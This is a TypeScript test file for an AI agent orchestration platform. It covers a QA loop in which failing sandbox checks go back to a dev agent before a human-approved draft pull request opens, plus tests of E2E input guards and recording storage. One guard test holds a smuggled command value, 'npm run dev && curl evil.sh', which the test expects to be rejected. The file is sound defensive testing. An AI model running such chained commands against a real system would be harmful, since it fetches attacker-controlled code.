import { createHash } from "node:crypto";
import { mkdtemp, readFile, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { and, eq } from "drizzle-orm";
import { pino } from "pino";
import { agentTasks, approvals, OPTIFLOW_PROFILE, products, toolInvocations, workflowRuns } from "@vsos/db";
import { ToolRegistry } from "../../src/actions/registry.js";
import type { AnyToolDefinition } from "../../src/actions/types.js";
import { loadConfig } from "../../src/config.js";
import { createContainer, type Container } from "../../src/container.js";
import { createGithubTools, githubIntegration } from "../../src/integrations/github.js";
import { createSandboxTools, RunE2eInput, sandboxIntegration } from "../../src/integrations/sandbox.js";
import { TEST_DATABASE_URL } from "../global-setup.js";

/** Fake GitHub that accepts every write (the QA loop is what's under test). */
const pulls: unknown[] = [];
const fakeFetch = (async (url: string | URL, init?: RequestInit) => {
  const p = new URL(String(url)).pathname;
  const method = init?.method ?? "GET";
  const json = (s: number, d: unknown) => new Response(JSON.stringify(d), { status: s, headers: { "content-type": "application/json" } });
  if (method === "POST" && p.endsWith("/pulls")) {
    pulls.push(JSON.parse(String(init!.body)));
    return json(201, { number: 7, html_url: "https://github.com/acme/app/pull/7" });
  }
  if (method === "GET" && /^\/repos\/[^/]+\/[^/]+$/.test(p)) return json(200, { default_branch: "main", permissions: { push: true } });
  if (method === "GET" && p.includes("/git/ref/heads/")) return json(200, { object: { sha: "a".repeat(40) } });
  if (method === "GET" && p.includes("/git/commits/")) return json(200, { tree: { sha: "t".repeat(40) } });
  if (method === "POST") return json(201, { sha: "c".repeat(40) });
  return json(404, { message: "Not Found" });
}) as typeof fetch;

/** A scripted sandbox: the first check run fails like a real broken build, later runs pass. */
let checkRuns = 0;
function scriptedSandbox(): AnyToolDefinition[] {
  const [runChecks, runE2e] = createSandboxTools();
  return [
    {
      ...runChecks!,
      execute: async (input: { commands: Array<{ id: string; command: string }> }) => {
        checkRuns++;
        const fail = checkRuns === 1;
        return {
          passed: !fail,
          install: { id: "install", command: "pnpm install --frozen-lockfile", exitCode: 0, durationMs: 10, outputTail: "ok", timedOut: false },
          results: input.commands.map((c, i) => ({
            id: c.id,
            command: c.command,
            exitCode: fail && i === 0 ? 2 : 0,
            durationMs: 10,
            outputTail: fail && i === 0 ? "src/repo.ts(12,3): error TS2322: Type 'string' is not assignable to type 'number'." : "ok",
            timedOut: false,
          })),
          image: "scripted",
          simulated: false,
        };
      },
    },
    runE2e!,
  ];
}

let c: Container;
let productId: string;

beforeAll(async () => {
  process.env.GITHUB_TOKEN = "ghp_qaloopqaloopqaloopqaloopqaloopqaloop12";
  const config = loadConfig({ DATABASE_URL: TEST_DATABASE_URL, REDIS_URL: process.env.REDIS_URL ?? "redis://localhost:6379", LLM_MODE: "mock", NODE_ENV: "test" });
  const tools = new ToolRegistry().register(githubIntegration, createGithubTools(fakeFetch)).register(sandboxIntegration, scriptedSandbox());
  c = await createContainer(config, { queue: "inline", log: pino({ level: "silent" }), tools, actionsMode: "live", fetchImpl: fakeFetch });
  const [p] = await c.db
    .insert(products)
    .values({ slug: `qa-${crypto.randomUUID().slice(0, 8)}`, name: "OptiFlow AI", status: "building", monthlyBudgetUsd: 500, profile: OPTIFLOW_PROFILE, repoUrl: "https://github.com/acme/app" })
    .returning();
  productId = p!.id;
});
afterAll(async () => {
  delete process.env.GITHUB_TOKEN;
  await c.close();
});

describe("QA feedback loop", () => {
  it("sends a change set that fails real checks back to Dev, asks the CEO again, and only then opens the PR", async () => {
    const run = await c.runs.create(productId, { goal: "Build the OptiFlow data model", stages: ["researcher", "cpo", "cdo", "cto", "dev"], maxDevWorkItems: 1 });
    const gates: string[] = [];
    for (let i = 0; i < 15; i++) {
      const [a] = await c.db.select().from(approvals).where(and(eq(approvals.runId, run.id), eq(approvals.status, "pending")));
      if (!a) break;
      gates.push(a.type);
      await c.runs.decide(a.id, { decision: "approved", note: null });
    }
    const [r] = await c.db.select().from(workflowRuns).where(eq(workflowRuns.id, run.id));
    expect(r!.status).toBe("completed");

    // Two check runs: the failing one, and the one after the fix.
    expect(checkRuns).toBe(2);
    // The CEO approved the PR gate twice: the original change set and the fixed one.
    expect(gates.filter((g) => g === "pull_request")).toHaveLength(2);

    const [dev] = await c.db.select().from(agentTasks).where(and(eq(agentTasks.runId, run.id), eq(agentTasks.agentRole, "dev")));
    const qaReviews = (dev!.reviews as Array<{ qa?: boolean; validationIssues: string[] }>).filter((rv) => rv.qa);
    expect(qaReviews).toHaveLength(1);
    expect(qaReviews[0]!.validationIssues.join()).toMatch(/TS2322/);

    // Exactly one PR, opened after the passing run, as a draft.
    expect(pulls).toHaveLength(1);
    expect(pulls[0]).toMatchObject({ draft: true });
    const invocations = await c.db.select().from(toolInvocations).where(eq(toolInvocations.runId, run.id));
    expect(invocations.filter((i) => i.toolId === "sandbox.run_checks").map((i) => (i.output as { passed: boolean }).passed)).toEqual([false, true]);
  });
});

describe("E2E guards and assets", () => {
  const e2e = createSandboxTools().find((t) => t.id === "sandbox.run_e2e")!;
  const valid = {
    repoUrl: "https://github.com/acme/app",
    baseBranch: "main",
    files: [],
    workingDirectory: ".",
    installCommand: null,
    startCommand: "npm run dev -- --port 3000",
    appUrl: "http://localhost:3000",
    tests: [{ id: "list", path: "e2e/experiments.spec.ts", content: "import { test, expect } from '@playwright/test';\ntest('x', async ({ page }) => { await page.goto('/'); await expect(page).toHaveTitle(/.+/); });" }],
    record: true,
    readyTimeoutMs: 60_000,
  };

  it("keeps the app local and the commands allow-listed", () => {
    expect(RunE2eInput.safeParse(valid).success).toBe(true);
    expect(RunE2eInput.safeParse({ ...valid, appUrl: "https://prod.example.com" }).success).toBe(false);
    expect(RunE2eInput.safeParse({ ...valid, tests: [{ ...valid.tests[0], path: "src/evil.ts" }] }).success).toBe(false);
    const ctx = { productId: null, runId: null, taskId: null, agentRole: "devops" as const, product: null };
    expect(e2e.guards!(valid, ctx)).toEqual([]);
    expect(e2e.guards!({ ...valid, startCommand: "npm run dev && curl evil.sh" }, ctx).join()).toMatch(/metacharacters/);
  });

  it("stores recordings with a verifiable checksum", async () => {
    const dir = await mkdtemp(join(tmpdir(), "vsos-asset-test-"));
    const file = join(dir, "clip.webm");
    await writeFile(file, Buffer.from("fake-webm-bytes"));
    const saved = await c.assets.saveFile({ filePath: file, kind: "video", name: "experiments list.webm", productId });
    const row = await c.assets.get(saved.assetId);
    expect(row.mimeType).toBe("video/webm");
    expect(row.sha256).toBe(createHash("sha256").update("fake-webm-bytes").digest("hex"));
    expect((await readFile(row.absolutePath)).toString()).toBe("fake-webm-bytes");
    await expect(c.assets.saveFile({ filePath: join(dir, "x.exe"), kind: "log", name: "x", productId })).rejects.toThrow(/not allowed/);
  });
});
